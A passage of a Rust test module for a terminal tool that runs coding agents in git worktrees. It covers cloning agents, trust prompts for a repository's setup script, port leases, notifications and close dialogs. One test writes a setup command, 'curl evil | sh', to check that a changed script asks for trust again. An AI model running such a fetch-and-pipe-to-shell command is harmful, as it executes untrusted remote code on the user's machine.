        app.specs.insert(4, Spawn { kind: Kind::Claude, name: "c".into(), cwd: std::env::temp_dir(), command: None, prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() });
        app.agents.push(a);
        assert_eq!(app.open_agents()[0].session, None, "no message yet: --resume would find nothing");
        std::fs::write(&log, "{}\n").unwrap();
        assert_eq!(app.open_agents()[0].session.as_deref(), Some("1edd8d96-d5b4-47b7-98a2-3b9a0daa56b2"));
        // No log reported at all (another agent): the id alone decides.
        app.agents[0].transcript = None;
        let _ = std::fs::remove_file(&log);
        assert!(app.open_agents()[0].session.is_some());
        app.agents[0].shutdown();
    }

    /// A repository whose `.trix.toml` sets up and copies, and hasn't been
    /// trusted: each test's path is its own.
    fn repo_with_setup(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("trix-app-repo-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let dir = dir.canonicalize().unwrap();
        let git = |args: &[&str]| {
            let out = Command::new("git").arg("-C").arg(&dir).args(["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]).args(args).output().unwrap();
            assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        };
        git(&["init", "-q", "-b", "main"]);
        std::fs::write(dir.join(".gitignore"), ".env\n").unwrap();
        git(&["add", "."]);
        git(&["commit", "-q", "-m", "init"]);
        std::fs::write(dir.join(".env"), "A=1\n").unwrap();
        std::fs::write(dir.join(".trix.toml"), "[worktree]\nsetup = 'true'\ncopy = ['.env']\nports = 5\n").unwrap();
        dir
    }

    fn worktree_form(dir: &Path, name: &str) -> Modal {
        Modal::New(NewForm { kind: Kind::Custom, main: Vec::new(), more: false, field: 0, top: Default::default(), name: TextInput::new(name), name_touched: true, dir: TextInput::new(&dir.display().to_string()), folders: Folders::new(dir.to_path_buf(), Vec::new(), ""), prompt: TextInput::default(), worktree: true, args: TextInput::new("exec sleep 60"), error: None, skip_setup: false, create: None, preview: None, review: None })
    }

    fn asked(app: &mut App, dir: &Path, name: &str) {
        app.modal = Some(worktree_form(dir, name));
        draw_at(app, 120, 30);
        app.launch_form();
        assert!(matches!(app.modal, Some(Modal::TrustSetup(_))), "the form asks first");
        assert!(!worktree_path(dir, name).exists(), "and makes nothing yet");
        // As a frame showing all of it would.
        app.dialog_hidden.set(false);
    }

    fn trust_key(app: &mut App, code: KeyCode) {
        app.modal_key(KeyEvent::new(code, KeyModifiers::NONE));
    }

    fn repo_trusted(dir: &Path) -> bool {
        crate::worktree::RepoConfig::load(dir).unwrap().unwrap().trusted()
    }

    fn stop_all(app: &App) {
        for a in &app.agents {
            a.shutdown();
        }
    }

    fn git_out(dir: &Path, args: &[&str]) -> String {
        let out = Command::new("git").arg("-C").arg(dir).args(["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]).args(args).output().unwrap();
        assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    }

    #[test]
    fn a_clone_starts_where_its_original_is() {
        let dir = std::env::temp_dir().join(format!("trix-app-clone-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let dir = dir.canonicalize().unwrap();
        git_out(&dir, &["init", "-q", "-b", "main"]);
        std::fs::write(dir.join(".gitignore"), ".env\n").unwrap();
        std::fs::write(dir.join("a.txt"), "one\n").unwrap();
        std::fs::write(dir.join("b.txt"), "b\n").unwrap();
        git_out(&dir, &["add", "."]);
        git_out(&dir, &["commit", "-q", "-m", "init"]);
        let mut app = test_app();
        app.modal = Some(worktree_form(&dir, "x"));
        draw_at(&mut app, 120, 30);
        app.launch_form();
        assert_eq!(app.agents.len(), 1, "{:?}", app.toast.as_ref().map(|t| &t.text));
        // The original has moved on from main, and has every kind of change.
        let wt = worktree_path(&dir, "x");
        std::fs::write(wt.join("a.txt"), "two\n").unwrap();
        git_out(&wt, &["commit", "-q", "-am", "second"]);
        std::fs::write(wt.join("b.txt"), "staged\n").unwrap();
        git_out(&wt, &["add", "b.txt"]);
        std::fs::write(wt.join("b.txt"), "staged, then more\n").unwrap();
        std::fs::create_dir_all(wt.join("new")).unwrap();
        std::fs::write(wt.join("new/c.txt"), "untracked\n").unwrap();
        std::fs::write(wt.join(".env"), "SECRET=1\n").unwrap();
        // A repo inside it, which git lists as a folder: the files after it still come.
        std::fs::create_dir_all(wt.join("inner")).unwrap();
        git_out(&wt.join("inner"), &["init", "-q"]);
        std::fs::write(wt.join("z.txt"), "last\n").unwrap();
        let before = git_out(&wt, &["status", "--porcelain"]);

        app.clone_agent(app.agents[0].id);
        assert_eq!(app.agents.len(), 2, "{:?}", app.toast.as_ref().map(|t| &t.text));
        let clone = &app.agents[1];
        let cw = worktree_path(&dir, "x-2");
        assert_eq!((clone.name.as_str(), &app.specs[&clone.id].cwd), ("x-2", &cw));
        assert_eq!(clone.kind, Kind::Custom);
        assert_eq!(app.specs[&clone.id].command.as_deref(), Some("exec sleep 60"), "the same command");
        assert_eq!(app.focus, 1, "you're taken to it");
        assert_eq!(git_out(&cw, &["branch", "--show-current"]), "trix/x-2");
        assert_eq!(git_out(&cw, &["rev-parse", "HEAD"]), git_out(&wt, &["rev-parse", "HEAD"]), "at the original's commit, not main's");
        let read = |rel: &str| std::fs::read_to_string(cw.join(rel)).ok();
        assert_eq!(read("a.txt").as_deref(), Some("two\n"));
        assert_eq!(read("b.txt").as_deref(), Some("staged, then more\n"));
        assert_eq!(git_out(&cw, &["show", ":b.txt"]), "staged", "what was staged is staged");
        assert_eq!(read("new/c.txt").as_deref(), Some("untracked\n"));
        assert_eq!(read(".env"), None, "ignored files stay behind");
        assert_eq!(read("z.txt").as_deref(), Some("last\n"), "past the repo it couldn't copy");
        assert!(!cw.join("inner").exists());
        assert_eq!(git_out(&wt, &["status", "--porcelain"]), before, "the original is left as it was");

        // A worktree left from before isn't taken for the clone's.
        std::fs::create_dir_all(worktree_path(&dir, "x-3")).unwrap();
        app.clone_agent(app.agents[0].id);
        assert_eq!(app.agents.last().map(|a| a.name.as_str()), Some("x-4"));
        assert_eq!(app.specs[&app.agents[2].id].cwd, worktree_path(&dir, "x-4"));
        stop_all(&app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A repo, and an agent `name` in a worktree of it made by the form.
    fn repo_with_agent(tag: &str, name: &str) -> (App, PathBuf) {
        let dir = repo_with_setup(tag);
        // No setup to trust: the form starts it right away.
        std::fs::remove_file(dir.join(".trix.toml")).unwrap();
        let mut app = test_app();
        app.modal = Some(worktree_form(&dir, name));
        draw_at(&mut app, 120, 30);
        app.launch_form();
        assert_eq!(app.agents.len(), 1, "{:?}", app.toast.as_ref().map(|t| &t.text));
        (app, dir)
    }

    fn last_name(app: &App) -> &str {
        app.agents.last().map_or("", |a| a.name.as_str())
    }

    #[test]
    fn a_clone_of_a_clone_is_numbered_after_the_first_original() {
        crate::worktree::pretend_nobody();
        let (mut app, dir) = repo_with_agent("clone-family", "trix");
        app.clone_agent(app.agents[0].id);
        assert_eq!(last_name(&app), "trix-2");
        assert_eq!(app.toast.as_ref().unwrap().text, "cloned trix as trix-2");
        assert_eq!(app.agents[1].family.as_deref(), Some("trix"));
        app.clone_agent(app.agents[1].id);
        assert_eq!(last_name(&app), "trix-3", "not trix-2-2");
        assert_eq!(app.agents[2].family.as_deref(), Some("trix"));
        assert_eq!(app.specs[&app.agents[2].id].cwd, worktree_path(&dir, "trix-3"));
        // A renamed clone keeps its family: its clones are still trix-N.
        let id = app.agents[2].id;
        app.start_rename(id);
        app.modal = Some(Modal::Rename(id, TextInput::new("web")));
        app.modal_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        assert_eq!((app.agents[2].name.as_str(), app.agents[2].family.as_deref()), ("web", Some("trix")));
        // trix-3's worktree is still there, under the old name: skipped.
        app.clone_agent(id);
        assert_eq!(last_name(&app), "trix-4");
        assert_eq!(app.toast.as_ref().unwrap().text, "cloned web as trix-4 (trix-2 is an agent here; trix-3 is a leftover worktree: `trix worktrees`)");
        stop_all(&app);
    }

    #[test]
    fn a_name_that_ends_in_digits_is_never_cut() {
        crate::worktree::pretend_nobody();
        let (mut app, _dir) = repo_with_agent("clone-digits", "issue-1234");
        app.clone_agent(app.agents[0].id);
        assert_eq!(last_name(&app), "issue-1234-2");
        stop_all(&app);
    }

    #[test]
    fn the_clone_says_which_numbers_it_passed_over_and_why() {
        crate::worktree::pretend_nobody();
        let (mut app, dir) = repo_with_agent("clone-skipped", "x");
        for n in 2..=4 {
            std::fs::create_dir_all(worktree_path(&dir, &format!("x-{n}"))).unwrap();
        }
        // x-6's branch is there with no folder: a leftover too.
        git_out(&dir, &["branch", "trix/x-6"]);
        // And an agent here is named x-5, in no worktree of its own.
        app.spawn_quiet(sleeper("x-5", &dir)).unwrap();
        // Another session is in x-7's folder, though it's gone.
        crate::worktree::pretend_users("sidebar", "foo", &worktree_path(&dir, "x-7"));
        app.clone_agent(app.agents[0].id);
        crate::worktree::pretend_nobody();
        assert_eq!(last_name(&app), "x-8");
        assert_eq!(app.toast.as_ref().unwrap().text, "cloned x as x-8 (x-2…4, x-6 are leftover worktrees: `trix worktrees`; x-5 is an agent here; x-7 is in use in another session)");
        stop_all(&app);
    }

    #[test]
    fn a_clones_family_is_saved_and_restored() {
        let mut app = test_app();
        let tmp = std::env::temp_dir();
        let shell = SavedAgent { kind: "shell".into(), name: "trix-3".into(), cwd: tmp.clone(), command: None, session: None, pinned: false, inherited: Vec::new(), family: Some("trix".into()) };
        let json = serde_json::to_string(&shell).unwrap();
        assert!(json.contains("\"family\":\"trix\""));
        let old: SavedAgent = serde_json::from_str(r#"{"kind":"shell","name":"a","cwd":"/tmp"}"#).unwrap();
        assert_eq!(old.family, None, "a file from before still loads");
        assert!(!serde_json::to_string(&old).unwrap().contains("family"), "and an original writes none");
        app.pending_restore = Some(Saved::new(0, vec![shell]));
        app.restore_saved();
        assert_eq!(app.agents.len(), 1);
        assert_eq!(app.agents[0].family.as_deref(), Some("trix"));
        assert_eq!(app.open_agents()[0].family.as_deref(), Some("trix"), "saved again");
        let meta: crate::agent::Meta = serde_json::from_str(&serde_json::to_string(&app.agents[0].meta(0, false, None, false)).unwrap()).unwrap();
        assert_eq!(meta.family.as_deref(), Some("trix"), "its holder keeps it");
        let old: crate::agent::Meta = serde_json::from_str(r#"{"kind":"shell","name":"a","cwd":"/tmp","pos":0,"focused":false}"#).unwrap_or_default();
        assert_eq!(old.family, None);
        stop_all(&app);
    }

    #[test]
    fn a_worktree_another_session_is_in_is_not_reused() {
        let (mut app, dir) = repo_with_agent("reuse-elsewhere", "foo");
        let wt = worktree_path(&dir, "foo");
        let sub = wt.join("src");
        std::fs::create_dir_all(&sub).unwrap();
        // This session's agent, in a folder under it: reusing stays allowed.
        app.agents[0].cwd = sub.clone();
        if let Some(s) = app.specs.get_mut(&app.agents[0].id) {
            s.cwd = sub.clone();
        }
        crate::worktree::pretend_nobody();
        app.modal = Some(worktree_form(&dir, "foo"));
        // Named foo already: rename the first so the name is free.
        app.agents[0].name = "first".into();
        draw_at(&mut app, 120, 30);
        app.launch_form();
        assert!(app.modal.is_none(), "this session's agent in a subfolder doesn't stop a reuse");
        assert_eq!(last_name(&app), "foo");
        // Closed again: only another session is left in it.
        app.close(app.agents.last().unwrap().id);
        let n = app.agents.len();
        // Another session's agent, in a folder under it: refused, by name.
        crate::worktree::pretend_users("sidebar", "foo", &sub);
        app.modal = Some(worktree_form(&dir, "foo"));
        draw_at(&mut app, 120, 30);
        app.launch_form();
        let Some(Modal::New(f)) = &app.modal else { panic!("the form stays open") };
        assert_eq!(f.error.as_deref(), Some("trix/foo is foo's worktree in session sidebar: pick another name"));
        assert_eq!(app.agents.len(), n);
        // And `trix spawn --worktree` the same.
        app.modal = None;
        let (mine, theirs) = std::os::unix::net::UnixStream::pair().unwrap();
        let req = crate::control::Request::Spawn { kind: "custom".into(), name: Some("foo".into()), cwd: dir.clone(), command: Some("exec sleep 60".into()), prompt: None, worktree: true };
        crate::control::handle(&mut app, theirs, None, req, false);
        let mut mine = mine;
        let (_, json) = crate::session::read_frame(&mut mine).unwrap();
        let r: crate::control::Reply = serde_json::from_slice(&json).unwrap();
        crate::worktree::pretend_nobody();
        assert_eq!((r.code, r.err.as_str()), (1, "trix/foo is foo's worktree in session sidebar: pick another --name"));
        assert_eq!(app.agents.len(), n);
        stop_all(&app);
    }

    #[test]
    fn a_clone_is_saved_on_its_own_conversation_only() {
        let mut app = test_app();
        let mut a = crate::agent::test_agent(Kind::Claude);
        a.id = 7;
        a.session = Some("original".into());
        a.forked_from = Some("original".into());
        a.inherited = [(crate::usage::Bucket { model: "m".into(), fast: false, prompt: 0 }, crate::usage::Tokens { output: 5, ..Default::default() })].into();
        app.specs.insert(7, Spawn { kind: Kind::Claude, name: "c-2".into(), cwd: std::env::temp_dir(), command: None, prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() });
        app.agents.push(a);
        let saved = &app.open_agents()[0];
        assert_eq!((saved.session.as_deref(), saved.inherited.len()), (None, 0), "the original's: resumed, the clone would go on in it");
        // Its holder keeps it for a server after this one.
        let meta = app.agents[0].meta(0, false, None, false);
        assert_eq!((meta.forked_from.as_deref(), meta.inherited.len()), (Some("original"), 1));
        // Once the agent reports its own, that's saved, with what it started with.
        app.agents[0].session = Some("forked".into());
        let saved = &app.open_agents()[0];
        assert_eq!(saved.session.as_deref(), Some("forked"));
        assert_eq!(saved.inherited, crate::usage::to_list(&app.agents[0].inherited));
        // And its spend leaves it out.
        let full: crate::usage::Spend = [(crate::usage::Bucket { model: "m".into(), fast: false, prompt: 0 }, crate::usage::Tokens { output: 8, ..Default::default() })].into();
        app.handle(AppEvent::Spend(7, full));
        assert_eq!(crate::usage::total(&app.agents[0].spend).output, 3);
        app.agents[0].shutdown();
    }

    #[test]
    fn a_clone_outside_git_shares_the_folder() {
        let dir = std::env::temp_dir().join(format!("trix-app-clone-nogit-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let mut app = test_app();
        app.spawn(Spawn { kind: Kind::Custom, name: "s".into(), cwd: dir.clone(), command: Some("exec sleep 60".into()), prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() }).unwrap();
        // alt+l clones the focused agent.
        hit(&mut app, KeyCode::Char('l'), KeyModifiers::ALT);
        assert_eq!(app.agents.len(), 2, "{:?}", app.toast.as_ref().map(|t| &t.text));
        assert_eq!((app.agents[1].name.as_str(), &app.specs[&app.agents[1].id].cwd), ("s-2", &dir));
        assert!(app.agents[1].activity.contains("same folder"), "{}", app.agents[1].activity);
        // And the menu's Clone does the same.
        let id = app.agents[0].id;
        app.open_menu(id, None);
        hit(&mut app, KeyCode::Char('l'), KeyModifiers::NONE);
        assert_eq!(app.agents.last().map(|a| a.name.as_str()), Some("s-3"));
        stop_all(&app);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn enter_alone_never_trusts_a_repo() {
        let dir = repo_with_setup("enter");
        let mut app = test_app();
        asked(&mut app, &dir, "w");
        trust_key(&mut app, KeyCode::Enter);
        assert!(app.modal.is_none(), "it launched");
        assert!(!repo_trusted(&dir));
        let path = worktree_path(&dir, "w");
        assert!(path.is_dir() && !path.join(".env").exists(), "no copy");
        let id = app.agents[0].id;
        assert_eq!(app.specs[&id].runtime.setup, None, "no setup");
        stop_all(&app);
    }

    #[test]
    fn y_trusts_and_a_changed_file_asks_again() {
        let dir = repo_with_setup("yes");
        let mut app = test_app();
        asked(&mut app, &dir, "one");
        trust_key(&mut app, KeyCode::Char('y'));
        assert!(repo_trusted(&dir));
        let path = worktree_path(&dir, "one");
        assert_eq!(std::fs::read_to_string(path.join(".env")).unwrap(), "A=1\n");
        let id = app.agents[0].id;
        assert_eq!(app.specs[&id].runtime.setup.as_ref().map(|s| s.script.as_str()), Some("true"));
        assert_eq!(app.specs[&id].runtime.ports.map(|p| p.count), Some(5), "the repo's block size");

        std::fs::write(dir.join(".trix.toml"), "[worktree]\nsetup = 'curl evil | sh'\n").unwrap();
        asked(&mut app, &dir, "two");
        trust_key(&mut app, KeyCode::Esc);
        stop_all(&app);
    }

    #[test]
    fn n_starts_without_the_file_and_esc_goes_back() {
        let dir = repo_with_setup("no");
        let mut app = test_app();
        asked(&mut app, &dir, "w");
        trust_key(&mut app, KeyCode::Esc);
        let Some(Modal::New(f)) = &app.modal else { panic!("back on the form") };
        assert_eq!((f.name.text.as_str(), f.worktree, f.skip_setup), ("w", true, false), "as you left it");
        assert!(app.agents.is_empty() && !worktree_path(&dir, "w").exists());

        asked(&mut app, &dir, "w");
        trust_key(&mut app, KeyCode::Char('n'));
        assert!(!repo_trusted(&dir));
        assert!(!worktree_path(&dir, "w").join(".env").exists());
        assert_eq!(app.specs[&app.agents[0].id].runtime.setup, None);
        stop_all(&app);
    }

    #[test]
    fn a_dialog_not_on_screen_takes_no_yes() {
        let dir = repo_with_setup("hidden");
        let mut app = test_app();
        // Typed ahead: the Enter that opened it and a `y`, before any frame.
        app.modal = Some(worktree_form(&dir, "w"));
        draw_at(&mut app, 120, 30);
        app.launch_form();
        trust_key(&mut app, KeyCode::Char('y'));
        trust_key(&mut app, KeyCode::Enter);
        assert!(matches!(app.modal, Some(Modal::TrustSetup(_))), "still asking");
        assert!(!repo_trusted(&dir) && app.agents.is_empty());
    }

    #[test]
    fn a_worktrees_ports_last_as_long_as_an_agent_is_in_it() {
        let root = std::env::temp_dir().join(format!("trix-app-ports-{}", std::process::id()));
        let tree = root.join(".trix/worktrees/w");
        std::fs::create_dir_all(&tree).unwrap();
        let tree = tree.canonicalize().unwrap();
        let spec = |name: &str| Spawn { kind: Kind::Custom, name: name.into(), cwd: tree.clone(), command: Some("exec sleep 60".into()), prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() };
        let mut app = test_app();
        // How a layout or a restore starts one: ports, and no setup.
        let a = app.spawn_quiet(spec("a")).unwrap();
        let ports = app.specs[&a].runtime.ports.expect("a block");
        assert_eq!(app.specs[&a].runtime.setup, None);
        let b = app.spawn_quiet(spec("b")).unwrap();
        assert_eq!(app.specs[&b].runtime.ports, Some(ports), "a shared worktree shares them");

        // Reattached after a crash, its spec has no record of them.
        app.specs.get_mut(&a).unwrap().runtime = Default::default();
        let i = app.index_of(a).unwrap();
        app.restart(i);
        let a = app.agents[i].id;
        assert_eq!(app.specs[&a].runtime.ports, Some(ports), "the same block");

        app.close(a);
        assert_eq!(crate::worktree::leased(&tree), Some(ports), "b is still in it");
        app.close_many(&[b]);
        assert_eq!(crate::worktree::leased(&tree), None);
    }

    /// A worktree folder under `.trix/worktrees`, its own for each test.
    fn managed_tree(tag: &str) -> PathBuf {
        let root = std::env::temp_dir().join(format!("trix-app-tree-{tag}-{}", std::process::id()));
        let tree = root.join(".trix/worktrees/w");
        std::fs::create_dir_all(&tree).unwrap();
        tree.canonicalize().unwrap()
    }

    fn sleeper(name: &str, cwd: &Path) -> Spawn {
        Spawn { kind: Kind::Custom, name: name.into(), cwd: cwd.to_path_buf(), command: Some("exec sleep 60".into()), prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() }
    }

    #[test]
    fn ls_says_how_long_the_session_has_been_left_alone() {
        use std::time::SystemTime;
        let mut app = test_app();
        let t0 = SystemTime::UNIX_EPOCH + Duration::from_secs(1_000_000);
        let h = |n: u64| Duration::from_secs(n * 3600);
        app.clock = crate::idle::Clock::new(t0);
        app.clock.attached(t0);
        app.clock.detached(t0 + h(1));
        let head = |app: &App, now| app.listing_at(now).lines().next().unwrap().to_string();
        assert!(!head(&app, t0 + h(1)).contains("idle"), "{}", head(&app, t0 + h(1)));
        assert!(head(&app, t0 + h(28)).ends_with(" · detached 27h · idle 27h"), "{}", head(&app, t0 + h(28)));
        assert!(!app.listing_at(t0 + h(20)).contains("nobody and nothing"), "under a day");
        let text = app.listing_at(t0 + h(28));
        assert!(text.contains("has had nobody and nothing going on for 27h"), "{text}");
        app.clock.active(t0 + h(27));
        assert!(head(&app, t0 + h(28)).ends_with(" · detached 27h · idle 1h"), "an agent worked since");
        app.config.session.idle_after = None;
        app.clock.active_at = t0;
        assert!(!app.listing_at(t0 + h(100)).contains("nobody and nothing"), "off");
    }

    #[test]
    fn a_clicked_notification_shows_its_agent() {
        let mut app = test_app();
        let a = app.spawn_quiet(sleeper("a", Path::new("/tmp"))).unwrap();
        let b = app.spawn_quiet(sleeper("b", Path::new("/tmp"))).unwrap();
        app.set_focus(app.index_of(a).unwrap());
        app.agents[1].unseen = true;
        // Detached: nothing to raise, but the next attach shows it.
        app.client_pid = None;
        app.handle(AppEvent::NotifyClicked(Some(b)));
        assert_eq!(app.focus, app.index_of(b).unwrap());
        assert!(!app.agents[1].unseen, "seen now");
        app.handle(AppEvent::NotifyClicked(None));
        app.handle(AppEvent::NotifyClicked(Some(999)));
        assert_eq!(app.focus, app.index_of(b).unwrap(), "a closed agent's, or the workspace's: focus stays");

        // What only shows something closes, so the agent isn't behind it.
        app.modal = Some(Modal::Help);
        app.handle(AppEvent::NotifyClicked(Some(a)));
        assert!(app.modal.is_none() && app.focus == app.index_of(a).unwrap());
        // What you're typing into or answering stays.
        app.modal = Some(Modal::Rename(a, TextInput::default()));
        app.handle(AppEvent::NotifyClicked(Some(b)));
        assert!(matches!(app.modal, Some(Modal::Rename(..))));
        app.modal = Some(Modal::ConfirmQuit(0));
        app.handle(AppEvent::NotifyClicked(Some(a)));
        assert!(matches!(app.modal, Some(Modal::ConfirmQuit(_))));
        for x in &app.agents {
            x.shutdown();
        }
    }

    #[test]
    fn detaching_forgets_the_terminal_a_click_would_raise() {
        let mut app = test_app();
        app.client_pid = Some(4242);
        // alt+d: `Out::bye` takes the client before `Detached` arrives, so
        // only on_detach is there to forget it.
        app.on_detach();
        assert_eq!(app.client_pid, None);
    }

    #[test]
    fn a_notification_stops_waiting_once_its_news_is_old() {
        use crate::platform::Notice;
        let mut app = test_app();
        let a = app.spawn_quiet(sleeper("a", Path::new("/tmp"))).unwrap();
        let b = app.spawn_quiet(sleeper("b", Path::new("/tmp"))).unwrap();
        app.set_focus(app.index_of(a).unwrap());
        let first = Notice::default();
        app.keep_notice(About::Agent(b), Some(first.clone()));
        let budget = Notice::default();
        app.keep_notice(About::Budget, Some(budget.clone()));
        let second = Notice::default();
        app.keep_notice(About::Agent(b), Some(second.clone()));
        assert!(!first.waiting(), "a newer one about b replaces it");
        assert!(second.waiting() && budget.waiting());
        assert_eq!(app.notices.len(), 2);

        app.set_focus(app.index_of(b).unwrap());
        assert!(!second.waiting(), "b is seen: nothing to click for");
        assert!(budget.waiting());

        let many: Vec<Notice> = (0..MAX_NOTICES as u32 + 3).map(|i| {
            let n = Notice::default();
            app.keep_notice(About::Agent(1000 + i), Some(n.clone()));
            n
        }).collect();
        assert_eq!(app.notices.len(), MAX_NOTICES, "capped");
        assert!(!budget.waiting() && !many[0].waiting(), "the oldest go first");
        assert!(many.last().unwrap().waiting());

        app.shutdown_all();
        assert!(app.notices.is_empty() && many.iter().all(|n| !n.waiting()), "`trix kill` leaves none waiting");
    }

    #[test]
    fn every_way_an_agent_is_seen_or_closed_withdraws_its_notifications() {
        use crate::platform::Notice;
        let mut app = test_app();
        let a = app.spawn_quiet(sleeper("a", Path::new("/tmp"))).unwrap();
        let b = app.spawn_quiet(sleeper("b", Path::new("/tmp"))).unwrap();
        let c = app.spawn_quiet(sleeper("c", Path::new("/tmp"))).unwrap();
        let keep = |app: &mut App, about| {
            let n = Notice::default();
            app.keep_notice(about, Some(n.clone()));
            n
        };

        // Back to trix's terminal, on the agent it was showing.
        app.set_focus(app.index_of(a).unwrap());
        app.handle(AppEvent::FocusLost);
        let on_a = keep(&mut app, About::Agent(a));
        app.handle(AppEvent::FocusGained);
        assert!(!on_a.waiting(), "focus gained: a is seen");

        // Closing an agent: its own go, and so do those of the agent that
        // slides into its place.
        let on_b = keep(&mut app, About::Agent(b));
        let on_c = keep(&mut app, About::Agent(c));
        app.set_focus(app.index_of(c).unwrap());
        let on_c = { assert!(!on_c.waiting()); keep(&mut app, About::Agent(c)) };
        app.set_focus(app.index_of(a).unwrap());
        let ic = app.index_of(c).unwrap();
        app.agents[ic].unseen = true;
        let on_c_again = keep(&mut app, About::Agent(c));
        assert!(!on_c.waiting() && on_c_again.waiting());
        app.close(b);
        assert!(!on_b.waiting(), "closed: nothing to show");
        assert!(on_c_again.waiting(), "c isn't looked at yet");
        app.close(a);
        assert_eq!(app.agents[app.focus].id, c);
        assert!(!on_c_again.waiting(), "c slid into focus: seen");

        // The workspace's budget and the month's are kept apart.
        let budget = keep(&mut app, About::Budget);
        let month = keep(&mut app, About::MonthlyBudget);
        assert!(budget.waiting() && month.waiting());
        for x in &app.agents {
            x.shutdown();
        }
    }

    #[test]
    fn an_agent_that_needs_you_past_idle_after_is_flagged() {
        let mut app = test_app();
        let id = app.spawn_quiet(sleeper("tester", Path::new("/tmp"))).unwrap();
        let i = app.index_of(id).unwrap();
        app.agents[i].set_state(State::Blocked, false);
        let now = std::time::SystemTime::now();
        app.agents[i].state_at = now - Duration::from_secs(27 * 3600);
        app.clock.active(now);
        let text = app.listing_at(now);
        assert!(text.contains("! tester in session default has needed you for 27h"), "{text}");
        assert!(!text.contains("nobody and nothing"), "the session itself isn't idle");
        stop_all(&app);
    }

    /// A repo with a trix worktree `w` and an idle agent `ra` in it.
    fn closing_in_worktree(tag: &str) -> (App, u32, PathBuf, PathBuf) {
        let dir = repo_with_setup(tag);
        let (wt, _, _) = make_worktree(&dir, "w").unwrap();
        let wt = wt.canonicalize().unwrap();
        let mut app = test_app();
        let id = app.spawn_quiet(sleeper("ra", &wt)).unwrap();
        app.agents[0].set_state(State::Idle, false);
        (app, id, dir, wt)
    }

    /// What the close dialog's check would find, answered now.
    fn answer_check(app: &mut App, trees: &[&Path]) {
        let token = app.close_check.as_ref().expect("a check is under way").token;
        let found = trees.iter().map(|t| crate::offer::look(t, crate::worktree::users_later(t.to_path_buf(), Vec::new(), Vec::new())).unwrap()).collect();
        app.handle(AppEvent::Offer(token, found));
    }

    fn press_in(app: &mut App, c: KeyCode) {
        app.modal_key(KeyEvent::new(c, KeyModifiers::NONE));
    }

    fn gone_soon(p: &Path) -> bool {
        for _ in 0..250 {
            if !p.exists() {
                return true;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        false
    }

    #[test]
    fn closing_the_last_agent_in_a_clean_merged_worktree_offers_r() {
        crate::worktree::pretend_nobody();
        let (mut app, id, dir, wt) = closing_in_worktree("offer-merged");
        app.ask_close(id);
        assert!(matches!(app.modal, Some(Modal::ConfirmClose(..))));
        answer_check(&mut app, &[&wt]);
        assert_eq!(crate::ui::close_line(&app, false).as_deref(), Some("Its worktree is clean and merged into main: r also removes it and trix/w."));
        assert_eq!(app.close_buttons(), CLOSE_REMOVE_BUTTONS, "y stays first: the default is close");
        app.dialog_hidden.set(false);
        press_in(&mut app, KeyCode::Char('r'));
        assert!(app.agents.is_empty(), "closed");
        assert!(gone_soon(&wt), "and its worktree removed");
        for _ in 0..250 {
            if Command::new("git").arg("-C").arg(&dir).args(["branch", "--list", "trix/w"]).output().unwrap().stdout.is_empty() {
                break;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        assert!(Command::new("git").arg("-C").arg(&dir).args(["branch", "--list", "trix/w"]).output().unwrap().stdout.is_empty(), "merged: its branch went too");
    }

    #[test]
    fn an_unmerged_clean_worktree_offers_to_remove_the_folder_only() {
        crate::worktree::pretend_nobody();
        let (mut app, id, dir, wt) = closing_in_worktree("offer-unmerged");
        std::fs::write(wt.join("new.txt"), "work\n").unwrap();
        for args in [&["add", "new.txt"][..], &["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", "commit", "-q", "-m", "work"]] {
            assert!(Command::new("git").arg("-C").arg(&wt).args(args).status().unwrap().success());
        }
        app.ask_close(id);
        answer_check(&mut app, &[&wt]);
        assert_eq!(crate::ui::close_line(&app, false).as_deref(), Some("Its worktree is clean; trix/w has 1 commit not in main: r also removes the folder, keeping trix/w."));
        app.dialog_hidden.set(false);
        // Enter on the r button, which tab gets to.
        press_in(&mut app, KeyCode::Tab);
        assert!(matches!(app.modal, Some(Modal::ConfirmClose(_, 1))));
        press_in(&mut app, KeyCode::Enter);
        assert!(app.agents.is_empty());
        assert!(gone_soon(&wt));
        assert!(!Command::new("git").arg("-C").arg(&dir).args(["branch", "--list", "trix/w"]).output().unwrap().stdout.is_empty(), "unmerged: the branch stays");
    }

    #[test]
    fn a_worktree_with_work_in_it_gets_no_r() {
        crate::worktree::pretend_nobody();
        let (mut app, id, _dir, wt) = closing_in_worktree("offer-dirty");
        std::fs::write(wt.join("draft.txt"), "unsaved\n").unwrap();
        app.ask_close(id);
        answer_check(&mut app, &[&wt]);
        let line = crate::ui::close_line(&app, false).unwrap();
        assert!(line.starts_with("Its worktree w stays: it has uncommitted work (1 untracked)"), "{line}");
        assert_eq!(app.close_buttons(), CONFIRM_BUTTONS);
        app.dialog_hidden.set(false);
        press_in(&mut app, KeyCode::Char('r'));
        assert_eq!(app.agents.len(), 1, "r isn't there: it keeps, like any other key");
        assert!(wt.exists());
        stop_all(&app);
    }

    #[test]
    fn until_the_check_answers_there_is_no_r_and_a_y_typed_ahead_only_closes() {
        crate::worktree::pretend_nobody();
        let (mut app, id, _dir, wt) = closing_in_worktree("offer-ahead");
        app.ask_close(id);
        assert_eq!(crate::ui::close_line(&app, false).as_deref(), Some("checking its worktree…"));
